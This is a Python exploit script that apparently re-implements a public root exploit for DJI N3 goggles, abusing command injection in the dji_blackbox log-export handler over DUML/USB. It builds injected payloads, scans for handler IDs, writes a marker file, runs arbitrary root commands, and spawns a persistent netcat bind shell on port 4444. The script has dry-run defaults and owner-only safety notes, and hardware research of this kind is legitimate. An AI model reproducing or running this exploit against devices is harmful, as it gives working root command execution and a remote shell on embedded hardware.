#!/usr/bin/env python3
"""N3 root entry via the stock dji_blackbox log-export RCE — Linux-native.

Independent re-implementation of the public E420Z finding
(github.com/E420Z/DJI-GOGGLE-N3-ADB-ROOT-SHELL-APP, docs/ROOT-EXPLOIT.md,
MIT+AGPL; tested by them on fw 0900 / 10.00.59.41 — OUR unit is fw
01.00.1000, so this is unproven here and the first probe tells us whether
the handler still exists).

Vector: DUML frame sender 0x0A -> 0x5D (dji_blackbox), cmd_set 0x19,
cmd_id 0x31, type 0x40, payload  01 02 00 <len> <client string> 00.
The handler copies the string into  "busybox df | grep <string>"  and
runs it with system() as uid 0 in u:r:dji_services:s0. Unquoted ⇒ shell
metacharacters work.

Reply codes: e8 = handler alive, grep found nothing (shell DID run);
00 = system() returned 0 (injected command succeeded); d7 = exporter busy;
e0 = no handler at that (cs,cid) on this build (ids may differ per build —
use --scan to relocate them rather than assuming absence).

Modes (ALL dry-run by default; --send --yes required to transmit):
  --probe           payload with client string "foo"  (read-only, no exec
                    side effects beyond the df|grep itself)
  --scan            sweep cmd_set 0x19 ids 0x00..0x7f with the "foo"
                    payload to locate the ext handler on OUR firmware
  --marker          foo;echo ODJI > /blackbox/system/odji_pwned.txt
                    then verify via blackbox listing (00 reply = exec)
  --cmd "C"         arbitrary command; MUST start with "foo;", < 255 B
  --shell           spawn persistent root shell on RNDIS 192.168.60.2:4444
                    (needs the RNDIS route up; connect with nc)

Safety: own hardware only. Writes nothing outside /blackbox/system (marker)
and the netcat listener; never touches /system, /vendor, OTP/RPMB/partitions.
Every frame is logged when OPENDJI_LOG_DIR (or --log-dir) is set.

Usage:
  exp_blackbox_rce.py --probe --send --yes
  exp_blackbox_rce.py --scan  --send --yes
  exp_blackbox_rce.py --marker --send --yes
  exp_blackbox_rce.py --cmd "foo;id > /blackbox/system/odji_id.txt" --send --yes
  exp_blackbox_rce.py --shell --send --yes
"""
import argparse
import json
import os
import subprocess
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from duml.client import DumlClient          # noqa: E402
from duml.transport import UsbTransport     # noqa: E402

SRC = 0x0A          # blackbox service only answers sender 0x0a
DST = 0x5D          # dji_blackbox
CS, CID = 0x19, 0x31

LOG_DIR = os.environ.get("OPENDJI_LOG_DIR", "")


def build_payload(client_string: str) -> bytes:
    b = client_string.encode()
    if len(b) > 254:
        raise SystemExit("client string too long (>254)")
    return bytes([0x01, 0x02, 0x00, len(b) & 0xFF]) + b + b"\x00"


def device_alive() -> bool:
    try:
        out = subprocess.run(["lsusb", "-d", "2ca3:0020"],
                             capture_output=True, text=True, timeout=5).stdout
        return bool(out.strip())
    except Exception:                                        # noqa: BLE001
        return False


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--probe", action="store_true")
    ap.add_argument("--cancel", action="store_true",
                    help="payload[0]=0x08 (log_export_cancel) to clear busy state")
    ap.add_argument("--stop", action="store_true",
                    help="payload[0]=0x02 (log_export_stop) to clear busy state")
    ap.add_argument("--scan", action="store_true")
    ap.add_argument("--marker", action="store_true")
    ap.add_argument("--shell", action="store_true")
    ap.add_argument("--cmd", default=None)
    ap.add_argument("--raw", default=None,
                    help="send an arbitrary client string (recon of the "
                         "string filter; still <255 B, logged, --send --yes)")
    ap.add_argument("--send", action="store_true", help="actually transmit")
    ap.add_argument("--yes", action="store_true", help="owner confirmation")
    ap.add_argument("--wait", type=float, default=0.6)
    ap.add_argument("--log-dir", default=LOG_DIR,
                    help="optional directory for blackbox-rce.{txt,jsonl}")
    args = ap.parse_args()

    if not (args.probe or args.scan or args.marker or args.shell or args.cmd
            or args.cancel or args.stop or args.raw):
        ap.error("pick a mode: --probe/--scan/--marker/--shell/--cmd/--cancel/--stop/--raw")
    if (args.marker or args.shell or args.cmd or args.scan or args.cancel
            or args.stop or args.raw) and not (args.send and args.yes):
        ap.error("this mode transmits — require --send --yes (dry-run otherwise)")
    if args.probe and not (args.send and args.yes):
        print("DRY-RUN (add --send --yes to transmit)")

    if args.cmd is not None:
        if not args.cmd.startswith("foo;"):
            raise SystemExit('refusing: --cmd must start with "foo;" (dedup prefix)')
        if len(args.cmd) > 254:
            raise SystemExit("refusing: command too long (>254)")
    if args.raw is not None and len(args.raw) > 254:
        raise SystemExit("refusing: raw string too long (>254)")

    if args.log_dir:
        os.makedirs(args.log_dir, exist_ok=True)
        logpath = os.path.join(args.log_dir, "blackbox-rce.txt")
        jlog = os.path.join(args.log_dir, "blackbox-rce.jsonl")
    else:
        logpath = os.devnull
        jlog = os.devnull

    if not device_alive():
        print("no N3 on USB bus (2ca3:0020)", file=sys.stderr)
        return 1

    def ctrl_payload(byte0: int) -> bytes:
        return bytes([byte0, 0x02, 0x00, 0x03]) + b"foo" + b"\x00"

    cmds: list[tuple[int, int, bytes, str]] = []
    if args.cancel:
        cmds.append((CS, CID, ctrl_payload(0x08), "cancel(08)"))
    if args.stop:
        cmds.append((CS, CID, ctrl_payload(0x02), "stop(02)"))
    if args.scan:
        for cid in range(0x00, 0x80):
            cmds.append((CS, cid, build_payload("foo"), f"scan 19/{cid:02x}"))
        # in case the ext table moved to another cmd_set on this build:
        # every set at the known id 0x31
        for cs in range(0x00, 0x100):
            if cs != CS:
                cmds.append((cs, 0x31, build_payload("foo"), f"scan {cs:02x}/31"))
    if args.probe:
        cmds.append((CS, CID, build_payload("foo"), "probe 19/31 'foo'"))
    if args.marker:
        cmds.append((CS, CID, build_payload(
            "foo;echo ODJI > /blackbox/system/odji_pwned.txt"), "marker"))
    if args.shell:
        cmds.append((CS, CID, build_payload(
            "foo;(while true; do /system/xbin/busybox nc -l -p 4444 "
            "-e /system/bin/sh; done 2>/dev/null &)"), "shell:4444"))
    if args.cmd:
        cmds.append((CS, CID, build_payload(args.cmd), f"cmd {args.cmd!r}"))
    if args.raw is not None:
        cmds.append((CS, CID, build_payload(args.raw), f"raw {args.raw!r}"))

    with open(logpath, "a", buffering=1) as log, \
            open(jlog, "a", buffering=1) as jl, \
            UsbTransport.find() as t:
        client = DumlClient(t, source=SRC, seq=0xE000)
        log.write(f"# {time.strftime('%H:%M:%S')} blackbox-rce run: "
                  f"{[(f'{c:#04x}/{i:#04x}', n) for c, i, _, n in cmds]}\n")

        def ex(cs, cid, payload, label):
            if not args.send:
                print(f"DRY  0a->5d {cs:02x}/{cid:02x} payload={payload.hex()}  [{label}]")
                return None
            req = client.send(DST, cs, cid, payload, cmd_type=0x40)
            log.write(f"TX 0a->5d seq={req.seq:#06x} {cs:02x}/{cid:02x} "
                      f"[{len(payload)}B] {payload.hex()}\n")
            frames = []
            end = time.monotonic() + args.wait
            while time.monotonic() < end:
                frames.extend(client.drain(0.1))
            for fr in frames:
                log.write(f"RX {fr.sender:02x}->{fr.receiver:02x} "
                          f"seq={fr.seq:#06x} t={fr.cmd_type:#04x} "
                          f"{fr.cmd_set:02x}/{fr.cmd_id:02x} "
                          f"[{len(fr.payload)}B] {fr.payload.hex()}\n")
            reps = [f for f in frames if f.seq == req.seq
                    and (f.cmd_set, f.cmd_id) == (cs, cid)]
            if reps:
                pl = reps[0].payload
                jl.write(json.dumps({"t": round(time.time(), 3), "label": label,
                                     "cs": f"{cs:#04x}", "cid": f"{cid:#04x}",
                                     "reply": pl.hex()}) + "\n")
                jl.flush()
                tag = {b"\xe8": "e8 (handler ALIVE, df|grep failed = shell ran)",
                       b"\x00": "00 (system() returned 0 = injected cmd OK)",
                       b"\xd7": "d7 (exporter busy)",
                       b"\xe0": "e0 (no handler here)"}.get(pl, pl.hex())
                print(f"RX   {cs:02x}/{cid:02x} [{label}]: {len(pl)}B -> {tag}")
                return pl
            print(f"RX   {cs:02x}/{cid:02x} [{label}]: silent")
            return None

        from duml.transport import TransportError
        for cs, cid, payload, label in cmds:
            if not device_alive():
                print("!! device gone"); break
            try:
                ex(cs, cid, payload, label)
            except TransportError as exc:
                print(f"!! transport error on {cs:02x}/{cid:02x}: {exc}")
                log.write(f"# transport error: {exc}\n")
                if not device_alive():
                    print("!! device gone mid-run"); break
            time.sleep(0.15)

    if args.log_dir:
        print(f"log: {logpath} / {jlog}")
    if args.marker and args.send:
        print("verify marker via ADB or blackbox export listing")
    if args.shell and args.send:
        print("connect root shell with:  nc 192.168.60.2 4444   (RNDIS route must be up)")
    return 0


if __name__ == "__main__":
    sys.exit(main())
